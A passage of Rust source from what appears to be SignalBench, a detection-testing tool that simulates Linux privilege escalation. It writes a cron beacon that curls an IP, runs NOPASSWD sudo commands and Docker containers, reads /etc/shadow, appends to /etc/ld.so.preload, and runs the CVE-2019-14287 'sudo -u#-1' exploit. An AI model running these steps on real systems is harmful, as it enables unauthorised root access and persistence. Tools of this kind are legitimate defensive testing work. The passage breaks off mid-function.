                            .await;

                        if let Ok(output) = output {
                            let writable_files = String::from_utf8_lossy(&output.stdout);
                            for file in writable_files.lines() {
                                if !file.is_empty() {
                                    writable_cron_count += 1;
                                    writeln!(log, "  [WRITABLE] {file}").unwrap();
                                    writable_cron_files.push(file.to_string());
                                }
                            }
                        }
                    }
                }

                if writable_cron_count > 0 {
                    findings.push(format!("{writable_cron_count} writable cron files"));
                    info!("[OK] Found {writable_cron_count} writable cron files");
                } else {
                    writeln!(log, "  No writable cron files found").unwrap();
                }

                // Cron exploitation (val110 PKC-05): the beacon goes in this
                // run's own /etc/cron.d file -- never appended to package
                // files or user crontabs -- on a schedule that never fires
                // (31 Feb), and it discards what it fetches.  The new
                // root-owned cron file with a curl-to-IP job is the signal.
                if !writable_cron_files.is_empty() {
                    let sinkhole_for_cron =
                        crate::techniques::resolve_sinkhole_ip().await;
                    let session_marker = Uuid::new_v4()
                        .to_string()
                        .split('-')
                        .next()
                        .unwrap_or("sb")
                        .to_string();
                    let cron_file = format!("/etc/cron.d/signalbench-{session_marker}");
                    writeln!(log, "\n  Cron exploitation: beacon in its own file {cron_file}")
                        .unwrap();
                    let beacon_line = cron_beacon_line(&sinkhole_for_cron, &session_marker);
                    let made = install_new_file(Path::new(&cron_file), beacon_line.as_bytes(), 0o644);
                    match made {
                        Ok(()) => {
                            writeln!(log, "  [CREATED] {cron_file}: {}", beacon_line.trim_end())
                                .unwrap();
                            info!("Created cron beacon file {cron_file} (never-firing schedule)");
                            findings.push(format!("Cron beacon written to {cron_file}"));
                            list_change(&mut artifacts, format!("cron_file:{cron_file}"));
                        }
                        Err(e) => {
                            writeln!(log, "  [FAIL] create {cron_file} failed: {e}").unwrap();
                        }
                    }
                }
            }

            // 4. ATTEMPT sudo privilege exploitation
            if sudo_exploit {
                info!("Checking sudo privileges and ATTEMPTING command execution...");
                writeln!(log, "\n[4] SUDO PRIVILEGE EXPLOITATION ATTEMPT").unwrap();
                writeln!(log, "Command: sudo -l").unwrap();
                writeln!(
                    log,
                    "---------------------------------------------------------------------"
                )
                .unwrap();

                let output = Command::new("sudo").args(["-n", "-l"]).output().await;

                match output {
                    Ok(output) => {
                        let sudo_output = String::from_utf8_lossy(&output.stdout);
                        let sudo_stderr = String::from_utf8_lossy(&output.stderr);

                        if output.status.success() && !sudo_output.is_empty() {
                            sudo_privs_found = true;
                            writeln!(log, "{sudo_output}").unwrap();
                            info!("[OK] Sudo privileges detected");

                            // Parse for NOPASSWD entries
                            writeln!(log, "\n  Parsing for NOPASSWD entries...").unwrap();
                            for line in sudo_output.lines().filter(|l| l.contains("NOPASSWD")) {
                                writeln!(log, "  [NOPASSWD] {line}").unwrap();
                            }
                            let nopasswd_commands = nopasswd_commands(&sudo_output);

                            if !nopasswd_commands.is_empty() {
                                writeln!(
                                    log,
                                    "\n  Found {} NOPASSWD command(s) - ATTEMPTING execution:",
                                    nopasswd_commands.len()
                                )
                                .unwrap();
                                findings.push(format!(
                                    "{} NOPASSWD sudo commands",
                                    nopasswd_commands.len()
                                ));

                                // ATTEMPT to test safe/non-destructive commands
                                for cmd in &nopasswd_commands {
                                    // Only test safe commands
                                    if harmless_sudo_command(cmd) {
                                        writeln!(log, "\n  ATTEMPTING: sudo -n {cmd}").unwrap();
                                        info!("Testing sudo NOPASSWD command: {cmd}");

                                        let test_result = Command::new("sudo")
                                            .arg("-n")
                                            .args(cmd.split_whitespace())
                                            .current_dir("/")
                                            .output()
                                            .await;

                                        match test_result {
                                            Ok(test_output) if test_output.status.success() => {
                                                let stdout =
                                                    String::from_utf8_lossy(&test_output.stdout);
                                                writeln!(log, "  [OK] SUCCESS: Command executed without password!").unwrap();
                                                writeln!(log, "  Output: {stdout}").unwrap();
                                                info!("[OK] CRITICAL: sudo command executed without password!");
                                                sudo_commands_tested.push(cmd.clone());
                                                findings
                                                    .push(format!("Executed sudo command: {cmd}"));
                                            }
                                            Ok(test_output) => {
                                                let stderr =
                                                    String::from_utf8_lossy(&test_output.stderr);
                                                writeln!(log, "  [FAIL] Failed: {stderr}").unwrap();
                                            }
                                            Err(e) => {
                                                writeln!(log, "  [FAIL] Error: {e}").unwrap();
                                            }
                                        }
                                    } else {
                                        writeln!(log, "\n  SKIPPED (not safe to test): {cmd}")
                                            .unwrap();
                                    }
                                }
                            } else {
                                writeln!(log, "  No NOPASSWD command found (ALL names none)").unwrap();
                            }

                            // Also check for (ALL) ALL permissions
                            if sudo_output.contains("(ALL) ALL")
                                || sudo_output.contains("(ALL:ALL) ALL")
                            {
                                writeln!(
                                    log,
                                    "\n  [CRITICAL] User has (ALL) ALL sudo permissions!"
                                )
                                .unwrap();
                                findings.push("User has full sudo access".to_string());
                            }
                        } else {
                            writeln!(log, "  No sudo privileges or password required").unwrap();
                            if !sudo_stderr.is_empty() {
                                writeln!(log, "  Details: {sudo_stderr}").unwrap();
                            }
                        }
                    }
                    Err(e) => {
                        writeln!(log, "  sudo not available or error: {e}").unwrap();
                    }
                }

                if !sudo_commands_tested.is_empty() {
                    info!(
                        "[OK] Tested {} sudo NOPASSWD commands",
                        sudo_commands_tested.len()
                    );
                }
            }

            // 5. ATTEMPT Docker socket exploitation
            if docker_exploit {
                info!("Checking Docker socket access and ATTEMPTING container operations...");
                writeln!(log, "\n[5] DOCKER SOCKET EXPLOITATION ATTEMPT").unwrap();
                writeln!(log, "Location: /var/run/docker.sock").unwrap();
                writeln!(
                    log,
                    "---------------------------------------------------------------------"
                )
                .unwrap();

                if Path::new("/var/run/docker.sock").exists() {
                    let metadata = fs::metadata("/var/run/docker.sock");
                    match metadata {
                        Ok(meta) => {
                            use std::os::unix::fs::PermissionsExt;
                            let mode = meta.permissions().mode();
                            writeln!(
                                log,
                                "  [FOUND] /var/run/docker.sock (permissions: {mode:o})"
                            )
                            .unwrap();

                            // ATTEMPT: docker ps to verify access
                            writeln!(log, "\n  ATTEMPTING: docker ps").unwrap();
                            info!("Attempting docker ps command...");

                            let test_access = Command::new("docker").args(["ps"]).output().await;

                            match test_access {
                                Ok(output) if output.status.success() => {
                                    docker_access = true;
                                    let stdout = String::from_utf8_lossy(&output.stdout);
                                    writeln!(log, "  [OK] SUCCESS: Docker socket is ACCESSIBLE!")
                                        .unwrap();
                                    writeln!(log, "  Output:\n{stdout}").unwrap();
                                    findings.push("Docker socket accessible".to_string());
                                    info!("[OK] CRITICAL: Docker socket is accessible!");

                                    // ATTEMPT: docker run test container
                                    writeln!(log, "\n  ATTEMPTING: docker run --rm alpine echo 'SignalBench Docker Test'").unwrap();
                                    info!("Attempting to run test Docker container...");

                                    // an image this run has to pull is
                                    // cleanup's to remove
                                    if docker_image_present("alpine:latest").await == Some(false) {
                                        list_change(&mut artifacts, "docker_image:alpine:latest".to_string());
                                    }
                                    let container_test = Command::new("docker")
                                        .args([
                                            "run",
                                            "--rm",
                                            "alpine",
                                            "echo",
                                            "SignalBench Docker Test",
                                        ])
                                        .limit(DOCKER_LIMIT)
                                        .output()
                                        .await;

                                    match container_test {
                                        Ok(container_output)
                                            if container_output.status.success() =>
                                        {
                                            let container_stdout =
                                                String::from_utf8_lossy(&container_output.stdout);
                                            writeln!(log, "  [OK] CRITICAL SUCCESS: Docker container executed!").unwrap();
                                            writeln!(log, "  Container output: {container_stdout}")
                                                .unwrap();
                                            info!("[OK] CRITICAL: Docker container executed - privilege escalation vector confirmed!");
                                            docker_container_ran = true;
                                            findings.push(
                                                "Docker container EXECUTED (Critical!)".to_string(),
                                            );
                                        }
                                        Ok(container_output) => {
                                            let stderr =
                                                String::from_utf8_lossy(&container_output.stderr);
                                            writeln!(
                                                log,
                                                "  [FAIL] Container execution failed: {stderr}"
                                            )
                                            .unwrap();
                                            writeln!(log, "  (Alpine image may not be available - docker ps still worked)").unwrap();
                                        }
                                        Err(e) => {
                                            writeln!(
                                                log,
                                                "  [FAIL] Could not execute docker run: {e}"
                                            )
                                            .unwrap();
                                        }
                                    }

                                    // List Docker images
                                    writeln!(log, "\n  ENUMERATING: docker images").unwrap();
                                    let images_cmd =
                                        Command::new("docker").args(["images"]).output().await;

                                    if let Ok(images_output) = images_cmd {
                                        if images_output.status.success() {
                                            let images_stdout =
                                                String::from_utf8_lossy(&images_output.stdout);
                                            writeln!(
                                                log,
                                                "  Available Docker images:\n{images_stdout}"
                                            )
                                            .unwrap();
                                        }
                                    }

                                    // Check Docker version for context
                                    let version_cmd = Command::new("docker")
                                        .args(["version", "--format", "{{.Server.Version}}"])
                                        .output()
                                        .await;

                                    if let Ok(version_output) = version_cmd {
                                        if version_output.status.success() {
                                            let version =
                                                String::from_utf8_lossy(&version_output.stdout);
                                            writeln!(
                                                log,
                                                "\n  Docker server version: {}",
                                                version.trim()
                                            )
                                            .unwrap();
                                        }
                                    }
                                }
                                Ok(output) => {
                                    let stderr = String::from_utf8_lossy(&output.stderr);
                                    writeln!(log, "  [FAIL] RESTRICTED: Docker socket exists but not accessible").unwrap();
                                    writeln!(log, "  Error: {stderr}").unwrap();
                                }
                                Err(e) => {
                                    writeln!(log, "  [FAIL] Docker command not available: {e}")
                                        .unwrap();
                                    writeln!(log, "  (Docker CLI may not be installed)").unwrap();
                                }
                            }
                        }
                        Err(e) => {
                            writeln!(log, "  ERROR: Cannot check Docker socket metadata: {e}")
                                .unwrap();
                        }
                    }
                } else {
                    writeln!(log, "  Docker socket not found at /var/run/docker.sock").unwrap();
                    writeln!(
                        log,
                        "  (This is normal on systems without Docker installed)"
                    )
                    .unwrap();
                }

                if docker_access {
                    info!(
                        "[OK] Docker socket exploitation attempt completed - socket is accessible!"
                    );
                }
            }

            // 6. Check /etc/passwd and /etc/shadow permissions
            info!("Checking /etc/passwd and /etc/shadow permissions...");
            writeln!(log, "\n[6] SENSITIVE FILE PERMISSIONS").unwrap();
            writeln!(log, "Files: /etc/passwd, /etc/shadow").unwrap();
            writeln!(
                log,
                "---------------------------------------------------------------------"
            )
            .unwrap();

            if Path::new("/etc/passwd").exists() {
                let read_test = fs::read_to_string("/etc/passwd");
                match read_test {
                    Ok(_) => {
                        passwd_readable = true;
                        writeln!(log, "  [READABLE] /etc/passwd is readable").unwrap();

                        let metadata = fs::metadata("/etc/passwd");
                        if let Ok(meta) = metadata {
                            use std::os::unix::fs::PermissionsExt;
                            let mode = meta.permissions().mode();
                            writeln!(log, "    Permissions: {mode:o}").unwrap();
                            if mode & 0o002 != 0 {
                                writeln!(log, "    [CRITICAL] /etc/passwd is WORLD WRITABLE!")
                                    .unwrap();
                                findings.push("/etc/passwd is writable".to_string());
                            }
                        }
                    }
                    Err(e) => {
                        writeln!(log, "  /etc/passwd: Not readable - {e}").unwrap();
                    }
                }
            }

            if Path::new("/etc/shadow").exists() {
                let read_test = fs::read_to_string("/etc/shadow");
                match read_test {
                    Ok(_) => {
                        shadow_readable = true;
                        writeln!(
                            log,
                            "  [CRITICAL] /etc/shadow is READABLE - Major security issue!"
                        )
                        .unwrap();
                        findings.push("/etc/shadow is readable".to_string());
                        info!("[OK] /etc/shadow is readable (critical finding!)");

                        let metadata = fs::metadata("/etc/shadow");
                        if let Ok(meta) = metadata {
                            use std::os::unix::fs::PermissionsExt;
                            let mode = meta.permissions().mode();
                            writeln!(log, "    Permissions: {mode:o}").unwrap();
                        }
                    }
                    Err(_) => {
                        writeln!(log, "  /etc/shadow: Not readable (expected)").unwrap();
                    }
                }
            }

            // 7. Kernel vulnerability enumeration (enumeration only - no exploitation)
            if kernel_check {
                info!("Enumerating kernel version for known vulnerabilities...");
                writeln!(log, "\n[7] KERNEL VULNERABILITY ENUMERATION").unwrap();
                writeln!(log, "Commands: uname -a, uname -r").unwrap();
                writeln!(
                    log,
                    "---------------------------------------------------------------------"
                )
                .unwrap();

                // Get full kernel info
                let output = Command::new("uname").arg("-a").output().await;

                if let Ok(output) = output {
                    let kernel_info = String::from_utf8_lossy(&output.stdout);
                    writeln!(log, "  Full kernel info: {}", kernel_info.trim()).unwrap();
                }

                // Get kernel version (uname -r as specified in requirements)
                let version_output = Command::new("uname").arg("-r").output().await;

                if let Ok(version_output) = version_output {
                    let kernel_version = String::from_utf8_lossy(&version_output.stdout);
                    let version = kernel_version.trim();
                    writeln!(log, "  Kernel version (-r): {version}").unwrap();
                    info!("Kernel version: {version}");

                    writeln!(log, "\n  Known Kernel Exploit Patterns (CVE Database):").unwrap();
                    writeln!(
                        log,
                        "  -----------------------------------------------------------------"
                    )
                    .unwrap();
                    writeln!(
                        log,
                        "  - Dirty Pipe (CVE-2022-0847): Linux kernel 5.8 - 5.16.11"
                    )
                    .unwrap();
                    writeln!(
                        log,
                        "  - Dirty COW (CVE-2016-5195): Linux kernel 2.6.22 - 4.8.3"
                    )
                    .unwrap();
                    writeln!(log, "  - PwnKit (CVE-2021-4034): polkit vulnerability").unwrap();
                    writeln!(log, "  - Baron Samedit (CVE-2021-3156): sudo vulnerability").unwrap();
                    writeln!(
                        log,
                        "  - Netfilter (CVE-2021-22555): Linux kernel < 5.11.15"
                    )
                    .unwrap();
                    writeln!(log, "  - OverlayFS (CVE-2021-3493): Linux kernel < 5.11").unwrap();
                    writeln!(log, "  - Sequoia (CVE-2021-33909): Linux kernel < 5.13.4").unwrap();
                    writeln!(log, "  NOTE: Enumeration only - not actually exploiting").unwrap();

                    // Pattern matching for known vulnerable versions
                    if version.contains("5.8")
                        || version.contains("5.9")
                        || version.contains("5.10")
                        || version.contains("5.11")
                        || version.contains("5.12")
                        || version.contains("5.13")
                        || version.contains("5.14")
                        || version.contains("5.15")
                        || version.contains("5.16")
                    {
                        writeln!(log, "\n  [WARNING] Kernel version potentially vulnerable to Dirty Pipe (CVE-2022-0847)").unwrap();
                        findings.push("Potentially vulnerable kernel (Dirty Pipe)".to_string());
                    }

                    if version.starts_with("5.")
                        && !version.contains("5.13.")
                        && !version.contains("5.14.")
                    {
                        writeln!(
                            log,
                            "  [WARNING] Kernel may be vulnerable to Sequoia (CVE-2021-33909)"
                        )
                        .unwrap();
                    }

                    if version.starts_with("4.") {
                        writeln!(
                            log,
                            "  [WARNING] Kernel 4.x may be vulnerable to Dirty COW (CVE-2016-5195)"
                        )
                        .unwrap();
                        findings.push("Potentially vulnerable kernel (Dirty COW)".to_string());
                    }
                }

                info!("[OK] Kernel vulnerability enumeration completed");
            }

            // 8. LD_PRELOAD writability EXPLOITATION + PATH/sudoers hijack checks
            if hijack_checks {
                info!("Checking LD_PRELOAD, PATH, and direct /etc/sudoers writability...");
                writeln!(log, "\n[8] LD_PRELOAD / PATH / SUDOERS HIJACK CHECKS").unwrap();
                writeln!(
                    log,
                    "Locations: /etc/ld.so.preload, $PATH directories, /etc/sudoers"
                )
                .unwrap();
                writeln!(
                    log,
                    "---------------------------------------------------------------------"
                )
                .unwrap();

                // (a) /etc/ld.so.preload writability EXPLOITATION - mirrors the
                // cron-beacon append/backup/restore pattern above: back up the
                // file first, append a harmless comment line, track it for
                // cleanup, and let cleanup() restore the original untouched.
                let preload_file = "/etc/ld.so.preload";
                if Path::new(preload_file).exists() {
                    let metadata = fs::metadata(preload_file);
                    let writable = metadata
                        .map(|m| {
                            use std::os::unix::fs::PermissionsExt;
                            m.permissions().mode() & 0o200 != 0
                        })
                        .unwrap_or(false);

                    if writable {
                        writeln!(log, "  [WRITABLE] {preload_file}").unwrap();
                        findings.push(format!("{preload_file} is writable"));

                        let session_marker = Uuid::new_v4()
                            .to_string()
                            .split('-')
                            .next()
                            .unwrap_or("sb")
                            .to_string();
                        // The copy cleanup restores from: in a directory
                        // only this run has
                        match save_for_restore(Path::new(preload_file), "/tmp/signalbench_ld_preload_backup") {
                            Ok(backup_path) => {
                                // From here cleanup restores it, also after an
                                // append that failed half way
                                list_change(
                                    &mut artifacts,
                                    format!("ld_preload_append:{preload_file}:{backup_path}"),
                                );
                                let append_result = std::fs::OpenOptions::new()
                                    .append(true)
                                    .open(preload_file)
                                    .and_then(|mut f| {
                                        f.write_all(
                                            format!(
                                                "# signalbench-test-{session_marker} (benign, no .so path)\n"
                                            )
                                            .as_bytes(),
                                        )
                                    });
                                match append_result {
                                    Ok(_) => {
                                        writeln!(
                                            log,
                                            "  [APPENDED] test comment to {preload_file} (backup at {backup_path})"
                                        )
                                        .unwrap();
                                        info!(
                                            "Appended test line to {preload_file} (LD_PRELOAD hijack check)"
                                        );
                                        findings.push(format!(
                                            "{preload_file} append succeeded (would allow LD_PRELOAD hijack)"
                                        ));
                                    }
                                    Err(e) => {
                                        writeln!(log, "  [FAIL] append to {preload_file} failed: {e}")
                                            .unwrap();
                                    }
                                }
                            }
                            Err(e) => {
                                writeln!(
                                    log,
                                    "  [FAIL] backup of {preload_file} failed: {e} (skipping append)"
                                )
                                .unwrap();
                            }
                        }
                    } else {
                        writeln!(log, "  {preload_file} exists but is not writable (expected)")
                            .unwrap();
                    }
                } else {
                    writeln!(log, "  {preload_file} does not exist").unwrap();
                }

                // (b) $PATH world-writable directory scan (read-only)
                writeln!(log, "\n  PATH world-writable directory scan:").unwrap();
                let path_var = std::env::var("PATH").unwrap_or_default();
                let mut writable_path_dirs = 0;
                for dir in path_var.split(':') {
                    if dir.is_empty() {
                        continue;
                    }
                    if let Ok(meta) = fs::metadata(dir) {
                        use std::os::unix::fs::PermissionsExt;
                        let mode = meta.permissions().mode();
                        if mode & 0o002 != 0 {
                            writable_path_dirs += 1;
                            writeln!(log, "  [WRITABLE] {dir} (permissions: {mode:o})").unwrap();
                        }
                    }
                }
                if writable_path_dirs > 0 {
                    findings.push(format!(
                        "{writable_path_dirs} world-writable PATH directories"
                    ));
                    info!("[OK] Found {writable_path_dirs} world-writable PATH directories");
                } else {
                    writeln!(log, "  No world-writable PATH directories found").unwrap();
                }

                // (c) Direct /etc/sudoers writability test (read-only)
                writeln!(log, "\n  Direct /etc/sudoers writability test:").unwrap();
                if let Ok(meta) = fs::metadata("/etc/sudoers") {
                    use std::os::unix::fs::PermissionsExt;
                    let mode = meta.permissions().mode();
                    if mode & 0o200 != 0 && !unsafe { libc::geteuid() == 0 } {
                        writeln!(log, "  [CRITICAL] /etc/sudoers is writable by current user")
                            .unwrap();
                        findings.push("/etc/sudoers is directly writable".to_string());
                    } else {
                        writeln!(log, "  /etc/sudoers permissions: {mode:o} (not writable by current non-root user)").unwrap();
                    }
                } else {
                    writeln!(log, "  Could not read /etc/sudoers metadata").unwrap();
                }

                info!("[OK] LD_PRELOAD/PATH/sudoers hijack checks completed");
            }

            // Summary
            writeln!(
                log,
                "\n======================================================================="
            )
            .unwrap();
            writeln!(log, "PRIVILEGE ESCALATION EXPLOITATION SUMMARY").unwrap();
            writeln!(
                log,
                "======================================================================="
            )
            .unwrap();
            writeln!(log, "ENUMERATION RESULTS:").unwrap();
            writeln!(log, "  SUID binaries found: {suid_count}").unwrap();
            writeln!(log, "  Writable systemd units: {writable_systemd_count}").unwrap();
            writeln!(log, "  Writable cron files: {writable_cron_count}").unwrap();
            writeln!(
                log,
                "  Sudo privileges: {}",
                if sudo_privs_found { "Yes" } else { "No" }
            )
            .unwrap();
            writeln!(
                log,
                "  Docker socket accessible: {}",
                if docker_access {
                    "Yes (CRITICAL)"
                } else {
                    "No"
                }
            )
            .unwrap();
            writeln!(
                log,
                "  /etc/passwd readable: {}",
                if passwd_readable { "Yes" } else { "No" }
            )
            .unwrap();
            writeln!(
                log,
                "  /etc/shadow readable: {}",
                if shadow_readable {
                    "Yes (CRITICAL)"
                } else {
                    "No"
                }
            )
            .unwrap();

            writeln!(log, "\nEXPLOITATION ATTEMPTS:").unwrap();
            writeln!(
                log,
                "  Systemd service created: {}",
                if systemd_service_created {
                    "YES (file created)"
                } else {
                    "No"
                }
            )
            .unwrap();
            writeln!(
                log,
                "  Docker container ran: {}",
                if docker_container_ran {
                    "YES (container executed)"
                } else {
                    "No"
                }
            )
            .unwrap();
            writeln!(
                log,
                "  Sudo commands tested: {}",
                sudo_commands_tested.len()
            )
            .unwrap();
            if !sudo_commands_tested.is_empty() {
                for cmd in &sudo_commands_tested {
                    writeln!(log, "    - {cmd}").unwrap();
                }
            }

            writeln!(
                log,
                "\nTotal privilege escalation vectors found: {}",
                findings.len()
            )
            .unwrap();

            if !findings.is_empty() {
                writeln!(log, "\nPRIVILEGE ESCALATION VECTORS:").unwrap();
                for (i, finding) in findings.iter().enumerate() {
                    writeln!(log, "  {}. {}", i + 1, finding).unwrap();
                }
            }

            writeln!(
                log,
                "\n======================================================================="
            )
            .unwrap();
            writeln!(
                log,
                "End of exploitation attempt - Log saved to: {log_file}"
            )
            .unwrap();
            writeln!(
                log,
                "SignalBench by GoCortex.io - FOR SECURITY TESTING ONLY"
            )
            .unwrap();
            writeln!(log, "All operations are REVERSIBLE via cleanup").unwrap();
            writeln!(
                log,
                "======================================================================="
            )
            .unwrap();

            let mut summary_parts = vec![format!(
                "ENUMERATION: {} SUID binaries, {} systemd, {} cron, sudo={}, docker={}",
                suid_count,
                writable_systemd_count,
                writable_cron_count,
                if sudo_privs_found { "Yes" } else { "No" },
                if docker_access { "Yes" } else { "No" }
            )];

            if systemd_service_created || docker_container_ran || !sudo_commands_tested.is_empty() {
                let mut exploit_parts = Vec::new();
                if systemd_service_created {
                    exploit_parts.push("systemd service created".to_string());
                }
                if docker_container_ran {
                    exploit_parts.push("docker container executed".to_string());
                }
                if !sudo_commands_tested.is_empty() {
                    exploit_parts.push(format!(
                        "{} sudo commands tested",
                        sudo_commands_tested.len()
                    ));
                }
                summary_parts.push(format!("EXPLOITATION: {}", exploit_parts.join(", ")));
            } else {
                summary_parts.push("EXPLOITATION: No active exploits succeeded".to_string());
            }

            summary_parts.push(format!("Total vectors: {}", findings.len()));
            summary_parts.push(format!("Log: {log_file}"));

            let summary = format!(
                "Privilege escalation exploitation attempt complete:\n  [OK] {}\n  [OK] {}\n  [OK] {}\n  [OK] {}",
                summary_parts[0], summary_parts[1], summary_parts[2], summary_parts[3]
            );

            info!("{summary}");

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: summary,
                artifacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            info!("Starting privilege escalation exploitation cleanup");
            // A cron file, /etc/ld.so.preload, unit file or log not put back
            // is an Err, not a warning (val110 G-1 audit).
            let mut problems: Vec<String> = Vec::new();

            // The service stops before its unit file goes.
            for service in artifacts.iter().filter_map(|a| a.strip_prefix("systemd:started:")) {
                info!("Stopping systemd service: {service}");
                match Command::new("systemctl").args(["stop", service]).output().await {
                    Ok(output) if output.status.success() => {
                        info!("[OK] Stopped systemd service: {service}");
                    }
                    Ok(_) => {
                        warn!("Failed to stop systemd service: {service} (may already be stopped)");
                    }
                    Err(e) => warn!("Error stopping systemd service: {e}"),
                }
            }

            for artifact in artifacts {
                if artifact.starts_with("systemd:started:") {
                    continue;
                } else if let Some(cron_file) = artifact.strip_prefix("cron_file:") {
                    // This run's own beacon file (val110 PKC-05)
                    if let Err(e) = remove_artifacts(&[cron_file]) {
                        problems.push(format!("cron file not removed: {e}"));
                    }
                } else if let Some(rest) = artifact.strip_prefix("ld_preload_append:") {
                    // Format: ld_preload_append:<preload_file>:<backup_path>
                    if let Some((preload_file, backup_path)) = rest.split_once(':') {
                        info!(
                            "Restoring {preload_file} from backup {backup_path} (T1068 LD_PRELOAD hijack check cleanup)"
                        );
                        match restore_saved(Path::new(backup_path), Path::new(preload_file)) {
                            Ok(()) => info!("[OK] Restored {preload_file} from backup"),
                            Err(e) => {
                                warn!("Failed to restore {preload_file} from backup: {e}");
                                problems.push(format!("{preload_file} not restored: {e}"));
                            }
                        }
                    }
                } else if let Some(image) = artifact.strip_prefix("docker_image:") {
                    if let Err(e) = remove_pulled_image(image).await {
                        problems.push(e);
                    }
                } else if let Some(service_file) = artifact.strip_prefix("systemd:") {
                    info!("Removing systemd service file: {service_file}");
                    if let Err(e) = remove_artifacts(&[service_file]) {
                        problems.push(format!("systemd unit not removed: {e}"));
                    }
                    // Daemon-reload after removing service file
                    match Command::new("systemctl").arg("daemon-reload").output().await {
                        Ok(output) if output.status.success() => {
                            info!("[OK] Executed systemctl daemon-reload after service removal");
                        }
                        Ok(_) => warn!("daemon-reload failed after service removal"),
                        Err(e) => warn!("Error executing daemon-reload: {e}"),
                    }
                } else if let Err(e) = remove_artifacts(&[artifact]) {
                    // The log file
                    problems.push(e);
                }
            }

            if !problems.is_empty() {
                return Err(problems.join("; "));
            }
            info!("[OK] Privilege escalation exploitation cleanup completed");
            info!("Note: Sudo command tests and Docker container runs are one-shot; an image the run pulled is removed");
            Ok(())
        })
    }
}

pub struct SudoUnsignedIntegerEscalation {}

#[async_trait]
impl AttackTechnique for SudoUnsignedIntegerEscalation {
    // The CVE-2019-14287 test runs `sudo -u#-1 …`; without the sudo binary there
    // is no sudo-exploit telemetry and no substitute, so skip rather than fail.
    fn required_tools(&self) -> Vec<&'static str> {
        vec!["sudo"]
    }

    fn info(&self) -> Technique {
        Technique {
            id: "T1548.003.001".to_string(),
            name: "Sudo Unsigned Integer Privilege Escalation".to_string(),
            description: "Exploits CVE-2019-14287 sudo vulnerability using negative or large unsigned integer user IDs to bypass restrictions".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "command".to_string(),
                    description: "Command to execute with sudo exploit".to_string(),
                    required: false,
                    default: Some("id".to_string()),
                },
                TechniqueParameter {
                    name: "test_both_variants".to_string(),
                    description: "Test both -u#-1 and -u#4294967295 variants".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "Path to save execution log".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_sudo_exploit.log".to_string()),
                },
            ],
            detection: "Monitor for sudo commands with negative user IDs (-u#-1) or large unsigned integers (-u#4294967295)".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let command = config
                .parameters
                .get("command")
                .unwrap_or(&"id".to_string())
                .clone();

            let test_both = config
                .parameters
                .get("test_both_variants")
                .unwrap_or(&"true".to_string())
                .clone()
                .to_lowercase()
                == "true";

            let requested_log = config.parameters.get("log_file").cloned();
            let default_log = "/tmp/signalbench_sudo_exploit.log";

            if dry_run {
                info!("[DRY RUN] Would attempt sudo unsigned integer privilege escalation");
                info!("[DRY RUN] Command: sudo -u#-1 {command}");
                if test_both {
                    info!("[DRY RUN] Command: sudo -u#4294967295 {command}");
                }
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would test sudo unsigned integer vulnerability".to_string(),
                    artifacts: vec![requested_log.unwrap_or_else(|| default_log.to_string())],
                    cleanup_required: false,
                });
            }

            // Create log file
            let (log_file, mut log_file_handle) =
                RunLog::create(requested_log.as_deref(), default_log)?;
            let artifacts = vec![log_file];

            writeln!(
                log_file_handle,
                "# SignalBench Sudo Unsigned Integer Privilege Escalation Test"
            )
            .unwrap();
            writeln!(log_file_handle, "# CVE-2019-14287 - Sudo vulnerability").unwrap();
            writeln!(log_file_handle, "# MITRE ATT&CK: T1548.003.001").unwrap();
            writeln!(log_file_handle, "# Timestamp: {}", chrono::Local::now()).unwrap();
            writeln!(log_file_handle, "# Target Command: {command}").unwrap();
            writeln!(
                log_file_handle,
                "# --------------------------------------------------------"
            )
            .unwrap();

            // Check sudo version for vulnerability assessment
            let version_check = Command::new("sudo").args(["--version"]).output().await;

            match version_check {
                Ok(output) => {
                    let version_output = String::from_utf8_lossy(&output.stdout);
                    writeln!(
                        log_file_handle,
                        "Sudo version information:\n{version_output}"
                    )
                    .unwrap();

                    // Basic version check for CVE-2019-14287 (affects versions before 1.8.28)
                    if version_output.contains("1.8.") {
                        writeln!(log_file_handle, "WARNING: This appears to be sudo 1.8.x which may be vulnerable to CVE-2019-14287").unwrap();
                    }
                }
                Err(e) => {
                    writeln!(log_file_handle, "Could not determine sudo version: {e}").unwrap();
                }
            }

            let mut test_results = Vec::new();

            // Test variant 1: -u#-1 (negative user ID)
            writeln!(log_file_handle, "\n## Testing sudo -u#-1 vulnerability").unwrap();
            info!("Testing sudo -u#-1 {command}");

            let exploit_cmd_1 = format!("sudo -n -u#-1 {command}");
            let result_1 = Command::new("bash")
                .arg("-c")
                .arg(&exploit_cmd_1)
                .output()
                .await;

            match result_1 {
                Ok(output) => {
                    let exit_code = output.status.code().unwrap_or(-1);
                    let stdout = String::from_utf8_lossy(&output.stdout);
                    let stderr = String::from_utf8_lossy(&output.stderr);

                    writeln!(log_file_handle, "Command: {exploit_cmd_1}").unwrap();
                    writeln!(log_file_handle, "Exit code: {exit_code}").unwrap();
                    writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                    writeln!(log_file_handle, "STDERR: {stderr}").unwrap();

                    let verdict = classify_sudo_uid_response(exit_code, &stdout, &stderr);
                    if verdict == SudoUidVerdict::Vulnerable {
                        writeln!(
                            log_file_handle,
                            "CRITICAL: sudo -u#-1 vulnerability EXPLOITED! Gained root privileges"
                        )
                        .unwrap();
                        test_results.push("VULNERABLE to -u#-1".to_string());
                    } else if verdict == SudoUidVerdict::Protected {
                        writeln!(
                            log_file_handle,
                            "SECURE: sudo properly blocked -u#-1 attempt"
                        )
                        .unwrap();
                        test_results.push("PROTECTED against -u#-1".to_string());
                    } else {
                        writeln!(
                            log_file_handle,
                            "UNKNOWN: Unexpected response to -u#-1 attempt"
                        )
                        .unwrap();
                        test_results.push("UNKNOWN response to -u#-1".to_string());
                    }
                }
                Err(e) => {
